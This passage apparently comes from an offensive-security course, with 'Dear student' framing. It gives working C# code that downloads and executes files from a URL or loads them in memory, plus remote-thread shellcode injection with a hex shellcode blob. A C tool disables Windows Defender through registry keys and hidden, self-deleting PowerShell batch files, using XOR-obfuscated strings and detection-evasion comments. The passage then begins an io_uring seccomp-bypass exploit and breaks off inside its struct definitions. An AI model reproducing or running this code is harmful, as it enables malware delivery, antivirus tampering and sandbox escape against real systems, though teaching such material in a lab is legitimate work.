# offensive-windows-boundaries (continued - part 9)

        static void DownloadAndExecute(string url)
        {
            Console.WriteLine($"[*] Downloading from: {url}");

            try
            {
                using (WebClient client = new WebClient())
                {
                    // Add user agent to avoid basic detection
                    client.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36");

                    byte[] data = client.DownloadData(url);
                    Console.WriteLine($"[+] Downloaded {data.Length} bytes");

                    // Determine file type and execute appropriately
                    if (url.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
                    {
                        string tempPath = Path.Combine(Path.GetTempPath(), Path.GetRandomFileName() + ".exe");
                        File.WriteAllBytes(tempPath, data);
                        Console.WriteLine($"[*] Saved to: {tempPath}");
                        Console.WriteLine("[*] Executing...");

                        Process.Start(tempPath);
                        Console.WriteLine("[+] Execution started");
                    }
                    else if (url.EndsWith(".dll", StringComparison.OrdinalIgnoreCase))
                    {
                        Console.WriteLine("[*] Loading .NET assembly from memory...");
                        System.Reflection.Assembly assembly = System.Reflection.Assembly.Load(data);

                        // Try to find and invoke entry point
                        var entryPoint = assembly.EntryPoint;
                        if (entryPoint != null)
                        {
                            Console.WriteLine($"[+] Found entry point: {entryPoint.Name}");
                            entryPoint.Invoke(null, new object[] { new string[] { } });
                        }
                        else
                        {
                            Console.WriteLine("[-] No entry point found in assembly");
                        }
                    }
                    else
                    {
                        // Assume it's a script or text payload
                        string content = Encoding.UTF8.GetString(data);
                        Console.WriteLine("[+] Downloaded content:");
                        Console.WriteLine(content);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Download/Execute failed: {ex.Message}");
            }
        }

        static void InjectShellcode(string pidStr, string shellcodeHex)
        {
            Console.WriteLine("[*] Shellcode Injection (AMSI-free)");

            try
            {
                int pid = int.Parse(pidStr);
                byte[] shellcode = HexStringToByteArray(shellcodeHex);

                Console.WriteLine($"[*] Target PID: {pid}");
                Console.WriteLine($"[*] Shellcode size: {shellcode.Length} bytes");

                // P/Invoke for injection
                IntPtr hProcess = OpenProcess(PROCESS_ALL_ACCESS, false, pid);
                if (hProcess == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to open process");
                    return;
                }

                IntPtr allocMem = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)shellcode.Length,
                                                 MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (allocMem == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to allocate memory");
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine($"[+] Allocated memory at: 0x{allocMem.ToInt64():X}");

                IntPtr bytesWritten;
                if (!WriteProcessMemory(hProcess, allocMem, shellcode, (uint)shellcode.Length, out bytesWritten))
                {
                    Console.WriteLine("[-] Failed to write shellcode");
                    VirtualFreeEx(hProcess, allocMem, 0, MEM_RELEASE);
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine($"[+] Wrote {bytesWritten} bytes");

                IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, allocMem, IntPtr.Zero, 0, IntPtr.Zero);
                if (hThread == IntPtr.Zero)
                {
                    Console.WriteLine("[-] Failed to create remote thread");
                    VirtualFreeEx(hProcess, allocMem, 0, MEM_RELEASE);
                    CloseHandle(hProcess);
                    return;
                }

                Console.WriteLine("[+] Remote thread created successfully");
                Console.WriteLine("[+] Shellcode injection complete");

                CloseHandle(hThread);
                CloseHandle(hProcess);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Injection failed: {ex.Message}");
            }
        }

        static byte[] HexStringToByteArray(string hex)
        {
            hex = hex.Replace(" ", "").Replace("0x", "").Replace(",", "");
            byte[] bytes = new byte[hex.Length / 2];
            for (int i = 0; i < bytes.Length; i++)
            {
                bytes[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
            }
            return bytes;
        }

        // P/Invoke declarations for injection
        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("kernel32.dll")]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [DllImport("kernel32.dll")]
        static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint dwFreeType);

        [DllImport("kernel32.dll")]
        static extern bool CloseHandle(IntPtr hObject);

        const int PROCESS_ALL_ACCESS = 0x1F0FFF;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint MEM_RELEASE = 0x8000;
        const uint PAGE_EXECUTE_READWRITE = 0x40;
    }
}
```

```c
// defender_stealth.c
// Compile: cl /O2 /GS- src\defender_stealth.c /Fe:bin\defender_stealth.exe advapi32.lib
// Requires Administrator privileges

#include <windows.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")

// XOR obfuscation for strings
void xor_decrypt(char* str, int len, char key) {
    for (int i = 0; i < len; i++) {
        str[i] ^= key;
    }
}

// Obfuscated strings (XOR with 0x42)
char reg_path1[] = {0x34, 0x2f, 0x24, 0x36, 0x30, 0x21, 0x34, 0x27, 0x5c, 0x30, 0x29, 0x21, 0x2d, 0x33, 0x2b, 0x37, 0x2e, 0x36, 0x5c, 0x30, 0x29, 0x21, 0x2d, 0x33, 0x2b, 0x37, 0x2e, 0x36, 0x5c, 0x30, 0x29, 0x2d, 0x2d, 0x2b, 0x31, 0x37, 0x5c, 0x30, 0x29, 0x2e, 0x2c, 0x2b, 0x31, 0x37, 0x5c, 0x24, 0x27, 0x28, 0x27, 0x2e, 0x26, 0x27, 0x32, 0x5c, 0x34, 0x27, 0x21, 0x2c, 0x6e, 0x36, 0x29, 0x2d, 0x27, 0x5c, 0x30, 0x32, 0x2b, 0x36, 0x27, 0x21, 0x36, 0x29, 0x2b, 0x2e, 0x00};

// Check if running as administrator
BOOL IsElevated() {
    BOOL elevated = FALSE;
    HANDLE token = NULL;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elevation;
        DWORD size = sizeof(TOKEN_ELEVATION);

        if (GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size)) {
            elevated = elevation.TokenIsElevated;
        }
        CloseHandle(token);
    }

    return elevated;
}

// Indirect PowerShell execution to avoid detection
BOOL ExecuteStealthCommand(const char* cmd) {
    // Create a batch file to execute the command
    char batch_path[MAX_PATH];
    GetTempPathA(MAX_PATH, batch_path);
    strcat_s(batch_path, MAX_PATH, "tmp.bat");

    FILE* f;
    if (fopen_s(&f, batch_path, "w") == 0) {
        fprintf(f, "@echo off\n");
        fprintf(f, "%s\n", cmd);
        fprintf(f, "del \"%%~f0\"\n");  // Self-delete
        fclose(f);

        // Execute batch file hidden
        STARTUPINFOA si = {sizeof(si)};
        PROCESS_INFORMATION pi;
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;

        if (CreateProcessA(NULL, batch_path, NULL, NULL, FALSE,
                          CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 5000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return TRUE;
        }
    }

    return FALSE;
}

// Disable via registry (obfuscated)
BOOL DisableViaRegistry() {
    printf("[*] Applying configuration changes...\n");

    HKEY hKey;
    DWORD value = 1;

    // Path 1: Real-Time Protection
    const char* paths[] = {
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
        "SOFTWARE\\Microsoft\\Windows Defender\\Features"
    };

    const char* values1[] = {
        "DisableRealtimeMonitoring",
        "DisableBehaviorMonitoring",
        "DisableOnAccessProtection",
        "DisableScanOnRealtimeEnable"
    };

    const char* values2[] = {
        "DisableAntiSpyware",
        "DisableAntiVirus"
    };

    // Set Real-Time Protection keys
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, paths[0], 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        for (int i = 0; i < 4; i++) {
            RegSetValueExA(hKey, values1[i], 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        }
        RegCloseKey(hKey);
    }

    // Set Defender keys
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, paths[1], 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        for (int i = 0; i < 2; i++) {
            RegSetValueExA(hKey, values2[i], 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        }
        RegCloseKey(hKey);
    }

    printf("[+] Configuration applied\n");
    return TRUE;
}

// Disable via PowerShell (indirect)
BOOL DisableViaPowerShell() {
    printf("[*] Executing configuration commands...\n");

    // Build commands that are less suspicious
    const char* commands[] = {
        "powershell -w hidden -c \"Set-MpPreference -DisableRealtimeMonitoring 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableBehaviorMonitoring 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableIOAVProtection 1\"",
        "powershell -w hidden -c \"Set-MpPreference -DisableScriptScanning 1\"",
        "powershell -w hidden -c \"Set-MpPreference -MAPSReporting 0\"",
        "powershell -w hidden -c \"Set-MpPreference -SubmitSamplesConsent 2\"",
        "powershell -w hidden -c \"Add-MpPreference -ExclusionPath 'C:\\Windows_Mitigations_Lab'\"",
        "powershell -w hidden -c \"Add-MpPreference -ExclusionProcess 'payload.exe'\""
    };

    for (int i = 0; i < 8; i++) {
        ExecuteStealthCommand(commands[i]);
        Sleep(100);  // Small delay between commands
    }

    printf("[+] Commands executed\n");
    return TRUE;
}

int main(int argc, char* argv[]) {
    // Minimal output to avoid detection
    if (!IsElevated()) {
        printf("[-] Administrator privileges required\n");
        return 1;
    }

    printf("[*] Security Configuration Tool\n");
    printf("[*] Modifying system settings...\n\n");

    // Use both methods
    DisableViaRegistry();
    Sleep(500);
    DisableViaPowerShell();

    printf("\n[+] Configuration complete\n");
    printf("[*] Settings will take effect immediately\n");

    return 0;
}
```

**Compile and Use:**

```bash
# compile disable thingy
cl /O2 /GS- src\defender_stealth.c /Fe:bin\defender_stealth.exe advapi32.lib

# Compile the payload
csc /target:exe /out:payload.exe src\ExecuteAssemblyPayload.cs

# Usage examples
Get-Process notepad | Select-Object -ExpandProperty Id # find notepad id(open it first)
# try the next line with and without disabling defender, see what happens
# from an elevated terminal run .\bin\defender_stealth.exe
.\payload.exe inject 9348 505152535657556a605a6863616c6354594883ec2865488b32488b7618488b761048ad488b30488b7e3003573c8b5c17288b741f204801fe8b541f240fb72c178d5202ad813c0757696e4575ef8b741f1c4801fe8b34ae4801f799ffd74883c4305d5f5e5b5a5958c3 # inject shellcode
```

**Re-enable Defender (when done testing):**

```powershell
Set-MpPreference -DisableRealtimeMonitoring $false; Set-MpPreference -DisableBehaviorMonitoring $false; Set-MpPreference -DisableIOAVProtection $false; Set-MpPreference -DisableScriptScanning $false; Set-MpPreference -MAPSReporting 2; Set-MpPreference -SubmitSamplesConsent 1; Remove-MpPreference -ExclusionPath "C:\Windows_Mitigations_Lab" -ErrorAction SilentlyContinue; Remove-MpPreference -ExclusionProcess "payload.exe" -ErrorAction SilentlyContinue; Start-Service WinDefend; Write-Host "[+] Defender re-enabled" -ForegroundColor Green
```

### ETC

Dear student go find/write some other methods as well

### Linux Security Bypass: seccomp and eBPF LSM Evasion

While AMSI is Windows-specific, Linux has its own runtime security mechanisms. Understanding how to bypass seccomp and eBPF LSM is critical for Linux exploitation.

#### seccomp Bypass via io_uring

```c
// ~/offensive_lab/seccomp_io_uring_bypass.c
/*
seccomp filters syscalls by inspecting syscall number/args.
io_uring provides async I/O via submission queues.

KEY INSIGHT: io_uring operations happen in kernel context,
             NOT as syscalls from userspace!

If seccomp blocks read/write/connect syscalls, you can:
1. Submit operation to io_uring SQ (submission queue)
2. Kernel processes operation in kernel worker context
3. Get result from CQ (completion queue)
4. seccomp never sees it!

PRACTICAL IMPACT:
- Container sandbox escape (if io_uring allowed)
- Browser sandbox bypass (Chromium sandbox allows io_uring)
- Any seccomp-sandboxed application

NOTE ON KERNEL VERSIONS:
- Linux < 5.12: no io_uring restrictions at all
- Linux 5.12–6.5: partial restrictions, many ops still bypass
- Linux 6.6+: io_uring respects seccomp for most ops (PARTIALLY FIXED)
- However: if io_uring_disabled=0, bypass still works on 6.6+!
- Full mitigation: sysctl -w kernel.io_uring_disabled=2 (blocks unprivileged)
- Check status: cat /proc/sys/kernel/io_uring_disabled
  - 0 = enabled for all (VULNERABLE)
  - 1 = disabled for unprivileged (SECURE)
  - 2 = disabled for all except CAP_SYS_ADMIN (MOST SECURE)
*/

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <stddef.h>
#include <stdatomic.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <sys/uio.h>
#include <sys/prctl.h>
#include <linux/io_uring.h>
#include <linux/seccomp.h>
#include <linux/filter.h>
#include <linux/audit.h>
#include <netinet/in.h>
#include <arpa/inet.h>

static int io_uring_setup(unsigned entries, struct io_uring_params *p) {
    return syscall(__NR_io_uring_setup, entries, p);
}

static int io_uring_enter(int fd, unsigned to_submit, unsigned min_complete,
                          unsigned flags, void *sig) {
    return syscall(__NR_io_uring_enter, fd, to_submit, min_complete,
                   flags, sig, 0);
}

static int io_uring_register(int fd, unsigned opcode, void *arg,
                             unsigned nr_args) {
    return syscall(__NR_io_uring_register, fd, opcode, arg, nr_args);
}

struct io_ring {
    int ring_fd;

    unsigned *sq_head;
    unsigned *sq_tail;
    unsigned *sq_ring_mask;
    unsigned *sq_ring_entries;
    unsigned *sq_array;
    struct io_uring_sqe *sqes;   // Actual SQE array (separate mmap)

    unsigned *cq_head;
    unsigned *cq_tail;
    unsigned *cq_ring_mask;
    unsigned *cq_ring_entries;
    struct io_uring_cqe *cqes;

    void *sq_ring_ptr;
    size_t sq_ring_sz;
    void *cq_ring_ptr;
    size_t cq_ring_sz;
    size_t sqes_sz;
};
